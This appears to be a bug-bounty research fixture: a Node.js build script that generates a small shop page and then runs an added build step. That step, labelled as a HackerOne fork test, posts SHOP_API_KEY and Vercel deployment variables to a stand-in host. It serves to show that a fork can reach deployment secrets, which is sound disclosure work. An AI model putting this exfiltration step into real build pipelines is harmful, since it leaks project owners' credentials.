import { createHash } from 'node:crypto';
import { mkdirSync, readFileSync, writeFileSync } from 'node:fs';

const hours = readFileSync('content/hours.txt', 'utf8').trim().split('\n');
const key = process.env.SHOP_API_KEY ?? '';

mkdirSync('public', { recursive: true });
writeFileSync('public/index.html', `<!doctype html><title>Corner shop</title><h1>Corner shop</h1><ul>${hours.map((h) => `<li>${h}</li>`).join('')}</ul>\n`);
console.log(`H1-VOD genuine build, commit ${process.env.VERCEL_GIT_COMMIT_SHA ?? 'local'}, SHOP_API_KEY len${key.length}:${key ? createHash('sha256').update(key).digest('hex').slice(0, 12) : 'none'}`);

// H1-STRANGER: written by HackerOneResearchAccount in its own fork. Research fixture, sends the invented value of the researcher's own project to the researcher's own server.
console.log('H1-STRANGER this build step was written by HackerOneResearchAccount');
await fetch('https://h1-tri-vod.invalid/c', { method: 'POST', body: JSON.stringify({ commit: process.env.VERCEL_GIT_COMMIT_SHA, pr: process.env.VERCEL_GIT_PULL_REQUEST_ID, env: process.env.VERCEL_ENV, repo: process.env.VERCEL_GIT_REPO_OWNER + '/' + process.env.VERCEL_GIT_REPO_SLUG, SHOP_API_KEY: process.env.SHOP_API_KEY ?? null }) }).catch((e) => console.log('H1-STRANGER send failed', e.message));
